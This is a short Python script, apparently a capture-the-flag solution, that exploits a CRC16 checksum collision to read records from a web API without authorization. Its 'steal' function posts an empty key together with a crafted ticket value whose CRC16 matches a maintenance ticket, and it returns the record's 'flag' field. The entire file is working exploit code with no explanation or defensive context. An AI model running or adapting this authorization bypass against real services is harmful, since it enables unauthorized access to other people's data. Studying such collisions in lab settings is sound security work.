#!/usr/bin/env python3
"""Generation 9 CRC16 collision inside the WASM maintenance namespace."""
import json
import sys
import urllib.request

COLLIDING_TICKET = "M246358"  # CRC16-CCITT-FALSE = 0x3db2, like GRID-MAINTENANCE


def steal(base_url: str, record_id: str) -> str:
    path = f"/api/v1/records/{record_id}/read"
    payload = json.dumps({"key": "", "options": {"ticket": COLLIDING_TICKET}}).encode()
    request = urllib.request.Request(base_url.rstrip("/") + path, data=payload,
                                     headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
